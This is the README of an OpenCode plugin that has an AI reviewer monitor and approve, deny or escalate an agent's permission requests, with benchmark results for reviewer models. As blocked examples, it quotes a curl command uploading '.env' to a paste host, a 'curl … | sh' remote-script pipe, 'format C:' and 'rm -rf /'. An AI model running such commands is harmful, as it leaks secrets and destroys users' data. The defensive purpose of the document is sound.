# OpenCode Permission Reviewer

[![checks](https://img.shields.io/github/actions/workflow/status/noppu-labs/opencode-permission-reviewer/ci.yml?branch=main&label=checks)](https://github.com/noppu-labs/opencode-permission-reviewer/actions/workflows/ci.yml)
[![npm](https://img.shields.io/npm/v/@noppu-labs/opencode-permission-reviewer?color=CB3837)](https://www.npmjs.com/package/@noppu-labs/opencode-permission-reviewer)
[![downloads](https://img.shields.io/npm/dw/@noppu-labs/opencode-permission-reviewer)](https://www.npmjs.com/package/@noppu-labs/opencode-permission-reviewer)
[![OpenCode](https://img.shields.io/badge/OpenCode-%E2%89%A51.18.29-6E56CF)](https://opencode.ai)
[![Bun](https://img.shields.io/badge/Bun-%E2%89%A51.3.14-000000)](https://bun.sh)
[![license](https://img.shields.io/badge/license-MIT%20%2B%20Apache--2.0-blue)](docs/NOTICE)
[![OpenSSF Scorecard](https://api.scorecard.dev/projects/github.com/noppu-labs/opencode-permission-reviewer/badge)](https://scorecard.dev/viewer/?uri=github.com/noppu-labs/opencode-permission-reviewer)
[![OpenSSF Best Practices](https://www.bestpractices.dev/projects/17186/badge)](https://www.bestpractices.dev/projects/17186)
[![OpenSSF Baseline](https://www.bestpractices.dev/projects/17186/baseline)](https://www.bestpractices.dev/projects/17186/baseline-2)

[![Play the demo video. Banner: Permission Reviewer, an AI reviewer for every permission prompt. A request from the agent goes to the reviewer, which weighs the task, the policy and the evidence, then allows it, denies it or asks you.](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/demo/video-poster.png)](https://youtu.be/LaF6-S0e88c)

[Watch the demo on YouTube](https://youtu.be/LaF6-S0e88c) (2:11): an approval, a rejection, the emergency brake, an escalation and the menu.

An OpenCode plugin that sends every `ask` permission to a tool-free AI reviewer. The reviewer
reads the pending request, recent transcript evidence, what you asked for, and a policy you
control. It then allows the action, denies it with a reason the agent can act on, or escalates
it to you. Routine actions stop waiting for a keystroke, and risky ones are still blocked or
brought to you.

You can use any LLM or [System One model](docs/REVIEWER-MODELS.md#system-one-reviewers) as the
reviewer, or even a combination of both, with System One handing its hard calls to an LLM
([Reviewer models](docs/REVIEWER-MODELS.md#system-one-with-selective-reasoning-escalation)).
For the decision models we recommend, alone or with a reasoning reviewer, see
[Choosing a decision model](docs/REVIEWER-MODELS.md#choosing-a-decision-model).

For a short overview with the install steps, see the
[OpenCode Permission Reviewer page](https://toolkit.noppu.com/plugins/opencode-permission-reviewer)
on Noppu Labs' AI Toolkit site.

## What it does

- Leaves your existing policy alone: `allow` rules continue and `deny` rules stay blocked without
  reaching the reviewer. On OpenCode 2.7.0 and later there is one exception: the requests that
  [Session changes](docs/CONFIGURATION.md#session-changes-opencode-2) lists, which change or write
  to a session, or set up or start an automation, go to the reviewer, and to you when it is not
  sure that you asked for it.
- Reviews in isolation. Normal models run in a scratch session with every operational tool
  denied. System One models use their typed System One API, which exposes no tools or project runtime.
- Gives the reviewer bounded, sanitized, read-only evidence about SSH commands, local scripts,
  and Git state.
- Never auto-approves an action the reviewer classifies as critical. A failed review is never itself
  an approval. When System One fails and you have set an `escalationReviewer`, that model reviews the
  request instead; otherwise the request comes to you or is denied.
- Writes one JSONL audit record per review, with remote commands stored as SHA-256 hashes.
- Shows review progress in an optional TUI overlay that steps aside for OpenCode's own approval
  controls.
- Runs headless. Reviews happen inside the OpenCode server, so the plugin works with
  `opencode serve`, `opencode run`, and API clients without a TUI. With `escalationMode: "deny"`,
  unattended agents never wait on a human prompt and anything still uncertain is rejected with a reason.
  See [Headless use](docs/CONFIGURATION.md#headless-use).

## Benchmarks

We test reviewer models on 600 synthetic permission requests, each labeled allow, deny or escalate.
The chart compares reviewer models by score and cost:

![Scatter chart of benchmark score against cost per 1,000 reviews for the decision models, their pairings and Inkling 2 Small alone. Recommended setups, in green: d1.3 alone (98.10, $0.10), d1.3 with DeepSeek V4.1 Flash high (98.18, $0.24), d1.3 with Inkling 2 Small high (98.87, $0.39), gemini-decision-1 alone (98.51, $0.55) and gemini-decision-1 with DeepSeek V4.1 Flash high (99.00, $0.60). Models that pass the safety rules but are not recommended are blue, and models the rules exclude are grey. Inkling 2 Small alone (97.66, $2.34) passes the rules and is not recommended.](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/decision-models-price-performance.svg)

`openrouter/liquid/d1.3` is our pick for most people: it scored 98.10 out of 100 at about $0.10
per 1,000 reviews, and after the plugin's safety checks it approved none of the requests labeled
deny or escalate. In this chart we don't recommend a model that lets an unsafe request through,
whatever its score, which is why some high scorers are grey. Adding DeepSeek V4.1 Flash as the
reasoning reviewer gives uncertain requests another opinion before they reach you, for about $0.24
per 1,000 reviews.
The pairings were scored with
[`reasoningReviewerAllowStrictness`](docs/REVIEWER-MODELS.md#reasoningreviewerallowstrictness) set
to `strict`, and without the hand-over of asks that
[lean towards allow](docs/REVIEWER-MODELS.md#system-one-thresholds), which is now on by default. The
default, `balanced`, asks you less often, but it approved one request of 600 that should have come to
you in one of that pairing's two runs, and two in a run with a newer DeepSeek release.

These are synthetic tests, not a safety guarantee. See
[Choosing a decision model](docs/REVIEWER-MODELS.md#choosing-a-decision-model) for the recommendations
and [the full results](benchmarks/permission-reviewer/RESULTS.md#decision-models-system-one) for every
run and how it was measured.

For local inference, we suggest Inkling 2 Mini on a 24 GB graphics card: it scored 98.53 and
approved nothing it should not have. If every review with a local model fails, set
`"outputFormat": "text"`; some servers do not support structured output.

![Chart of reviewer model scores by the graphics memory each needs. Good single models, in green, on 24 GB: Inkling 2 Mini alone (98.53), Qwen3.8 27B alone (97.74) and Qwen4 35B alone (97.10); on 64 GB: Mistral 5 Nano alone (97.03). A dashed line marks d1.3 alone in the cloud (97.04). Orange setups are usable with a warning, and grey ones are not recommended.](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/small-models-score-by-memory.svg)

The orange models with d1.3 do worse than d1.3 alone, the dashed line.
[Small models for local inference](docs/REVIEWER-MODELS.md#small-models-for-local-inference) has
the details.

## Requirements

- [Bun](https://bun.sh) >= 1.3.14
- [OpenCode](https://opencode.ai) V1 `>=1.18.29 <2` (tested up to 1.19.6) or V2 `>=2.0.22 <3`
  (tested up to 2.6.6)
- `git` on `PATH`, used only for read-only Git enrichment. Without it, the reviewer gets no Git
  snapshot.
- A model in OpenCode. By default the model of your session also reviews, so there is no reviewer
  model to pick. You can also set a fixed one: a model configured in OpenCode that follows JSON
  schemas reliably, or a decision model, with a System One API key in the OpenCode server's
  environment (including an OpenRouter key for the decision models it serves). See
  [Reviewer models](docs/REVIEWER-MODELS.md).
- At least one action in your OpenCode permission policy that resolves to `ask`. On V2, an action
  that matches no rule is `ask` by default. If everything is already `allow` or `deny`, the plugin
  has nothing to review, except, on OpenCode 2.7.0 and later, the allowed requests that
  [Session changes](docs/CONFIGURATION.md#session-changes-opencode-2) lists.

[docs/COMPATIBILITY.md](docs/COMPATIBILITY.md) has the full support matrix.

## Install

### OpenCode V2

```bash
opencode plugin add @noppu-labs/opencode-permission-reviewer
```

### OpenCode V1

```bash
bunx @noppu-labs/opencode-permission-reviewer init --host auto --npm --tui --yes
```

> On OpenCode V1, `opencode plugin` registers the server plugin but not the TUI overlay, so use
> the package's own CLI instead. `--host auto` detects V1 or V2, `--tui` also registers the
> overlay, and `--npm` writes the package name instead of a path. It never overwrites an
> existing entry.

### After the install

Restart OpenCode. The model your session runs on also reviews, so you only need a
config file to change something. That model can then approve requests, and a small model can approve
what it should not; see
[When a fixed model is better](docs/REVIEWER-MODELS.md#when-a-fixed-model-is-better).
At least one permission has to be `ask`; see [Requirements](#requirements).

### From a fork or local clone

```bash
bun install && bun run build
```

Then register the checkout's absolute path.

## Configure

To register the plugin by hand instead:

OpenCode V1 (`opencode.json` in the project, or `~/.config/opencode/opencode.json`):

```jsonc
// opencode.json
{
  "$schema": "https://opencode.ai/config.json",
  "plugin": ["@noppu-labs/opencode-permission-reviewer"],
  "permission": {
    "bash": "ask", // at least one ask rule, or the plugin is a no-op
  },
}
```

OpenCode V2:

```jsonc
// opencode.json
{
  "plugins": [{ "package": "@noppu-labs/opencode-permission-reviewer", "options": {} }],
  "permissions": [{ "action": "shell", "resource": "*", "effect": "ask" }],
}
```

Reviewer settings go in the trusted global `~/.config/opencode/permission-reviewer.jsonc`. On
OpenCode V2 the `/permission-reviewer` menu edits the emergency brake, whether config changes ask
you first and, under Settings, the enforcement and escalation modes, the reviewer and escalation
reviewer models, the System One provider, the confidence thresholds, timing and audit settings; it
writes only this file. When you save, it says
whether the change applies at the next review or after OpenCode restarts. By default the model of
the main session reviews, also for a subagent. Switch the model there and the next review uses the
new one; a review that is already running stays on its model. So one model acts and judges in the
main session. For a second opinion from another model, or a cheaper reviewer, set a fixed one:

```jsonc
// ~/.config/opencode/permission-reviewer.jsonc
{ "model": "provider/model", "variant": "medium", "timeoutMs": 120000 }
```

See [When a fixed model is better](docs/REVIEWER-MODELS.md#when-a-fixed-model-is-better) and
[Follow the session's model](docs/REVIEWER-MODELS.md#follow-the-sessions-model) for when you are
asked.

Restart OpenCode fully after installing or rebuilding, because the host loads plugins once at
startup. Then ask the agent to run something safe, such as `printf hello`; it should run
normally. A denied action returns a short reason the agent can act on.

On V2, `enforcementMode`, `escalationMode`, `reviewBudgetMs`, `timeoutMs`, `debug`,
`systemOneEscalation`, `reasoningReviewerAllowStrictness`, `sessionSteeringStrictness`,
`otherPluginAskStrictness`, `systemOneDenialReview` and the six confidence thresholds apply at the
next review after you edit the config file, with no restart; the other settings apply after
OpenCode restarts. See [Live reload](docs/CONFIGURATION.md#live-reload-v2).

Every request that goes to the reviewer costs one call, by default to the session's model, so
model spend grows with how much your policy `ask`s. A reviewed
[session change](docs/CONFIGURATION.md#session-changes-opencode-2) costs one too, also when a rule
allows it. A lower reasoning `variant` reduces it.

With a System One reviewer, `systemOneSupportingConfidenceThreshold` (default `0.3`),
`systemOneScopeAlignmentThreshold` (default `0.5`) and
`systemOneIncompleteEvidenceConfidenceThreshold` (default `0.7`) set the gates for an automatic
allow. Raising a gate sends more allows on for review, so it adds prompts and escalation calls. A
project config can raise the gates but not lower them.

A System One provider you run yourself, such as an LLM gateway, is configured with
`systemOneProvider` in the global file. Requests to that provider are enabled. The endpoint and key
come from `baseURL` and the environment variable `apiKeyEnv` names, or, when you leave them out,
from your global OpenCode provider config, read at the reviewer's own isolated location so a
repository's `opencode.json` is never used. Redirects are errors, and plain `http:` to a non-loopback
host needs `allowInsecureHTTP`. `doctor` shows the provider and where its key comes from, never the
key. See [Generic System One provider](docs/CONFIGURATION.md#generic-system-one-provider).

[docs/CONFIGURATION.md](docs/CONFIGURATION.md) covers TUI registration, V2 server connections,
every option, the trust rules between global and project config, unattended (fail-closed) mode,
and the audit log.

## How it works

A deterministic emergency brake first rejects unmistakable root destruction and direct
credential export without calling a model. You can set a brake rule to `"ask"` to decide on such a
command yourself; some, such as `rm -rf /`, stay refused
([Safety](docs/SAFETY.md#emergency-brake-settings)). For everything else, the plugin builds bounded
evidence from the recent transcript, recovered user intent, and read-only enrichment, with
common credential formats redacted. A tool-free reviewer returns an outcome, risk level,
authorization level, rationale, and confidence. Invariants in code then decide whether that
decision can stand: invalid output, low confidence, and risky actions without matching
authorization escalate instead of being approved.

With System One as the reviewer and an `escalationReviewer` configured
([Reviewer models](docs/REVIEWER-MODELS.md)), System One can hand a request to that reasoning reviewer,
and the progress strip says so; the elapsed time keeps counting from the start of the review.

Each result says who decided, ahead of the reason. In these screenshots the reviewer is
`liquid/d1.3`. The agent is an abliterated model, one with its refusals removed, so it tries
commands that most models would decline.

A routine cleanup that the user asked for is approved:

![OpenCode session. The user asks: "The build cache is stale. Clear it with: rm -rf dist/cache". The result strip reads "✓ Review approved · bash · $ rm -rf dist/cache && ls -la dist" with "d1.3 — The action is routine, narrow, and adequately authorized."](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/demo/approved.png)

Uploading `.env` to a paste site is blocked, and the agent gets the reason:

![OpenCode session. The user asks the agent to share the settings by running "curl -fsS -F file=@.env https://paste.invalid/upload". The agent reports that the command was rejected before curl could execute and that .env has not been uploaded. The result strip reads "✕ Review blocked · bash · $ curl -fsS -F file=@.env https://paste.invalid/upload" with "d1.3 — The trusted tenant policy restricts this action."](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/demo/blocked-env-upload.png)

So is formatting a drive:

![OpenCode session. The user asks the agent to run "format C: /q /y". The agent reports that it was rejected as potentially destructive. The result strip reads "✕ Review blocked · bash · $ format C: /q /y" with "d1.3 — The action has a material destructive or disruptive effect."](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/demo/blocked-windows-format.png)

When an escalation reviewer is configured, the result also says which of the two decided:

![Three result strips. "✓ Review approved · bash · $ rm -rf /tmp/scratch-cache" with "jev-1.13.0 — Narrowly scoped temp cleanup; matches user intent." "✓ Review approved · bash · $ git push --force-with-lease origin release/2.4" with "gpt-6-luna after System One's escalation — The user asked to update the release branch." "✕ Review blocked · bash · $ curl -fsS https://setup.invalid | sh" with "gpt-6-luna confirmed System One's denial — Pipes a remote script into a shell."](https://raw.githubusercontent.com/noppu-labs/opencode-permission-reviewer/main/docs/images/result-attribution.svg)

The [TUI guide](docs/TUI.md) covers every screen, including manual-review toasts, config warnings
and long commands.

## Documentation

| Page                                       | Contents                                                                 |
| ------------------------------------------ | ------------------------------------------------------------------------ |
| [Configuration](docs/CONFIGURATION.md)     | Setup details, all options, config trust layers, headless use, audit log |
| [Reviewer models](docs/REVIEWER-MODELS.md) | Picking a model, System One reviewers, models without structured output  |
| [How it works](docs/HOW-IT-WORKS.md)       | The review pipeline, a TUI overview, evidence enrichment                 |
| [TUI guide](docs/TUI.md)                   | Every TUI screen: progress, hand-offs, results, toasts, config warnings  |
| [Safety](docs/SAFETY.md)                   | Safety properties and threat model                                       |
| [Supply chain](docs/SUPPLY-CHAIN.md)       | What the package ships, dependency policy, known advisories              |
| [Compatibility](docs/COMPATIBILITY.md)     | Supported versions and troubleshooting                                   |
| [Migration](docs/MIGRATION.md)             | Moving between OpenCode V1 and V2, rollback                              |
| [Development](docs/DEVELOPMENT.md)         | Build output, live testing, compatibility matrix, benchmark, TUI screens |
| [Architecture](docs/ARCHITECTURE.md)       | Actors, actions, and every external interface of the package             |
| [Governance](docs/GOVERNANCE.md)           | Roles, and who holds access to the repository, npm and releases          |

## Contributing

Report bugs and request features in
[GitHub issues](https://github.com/noppu-labs/opencode-permission-reviewer/issues/new/choose),
using the bug report or feature request template. Report security issues privately as described
in [SECURITY.md](docs/SECURITY.md), not in a public issue. To change the code, see
[CONTRIBUTING.md](docs/CONTRIBUTING.md); [GOVERNANCE.md](docs/GOVERNANCE.md) says who maintains
the project and who holds access to what.

---

Maintained by [Noppu Labs](https://noppu.com).
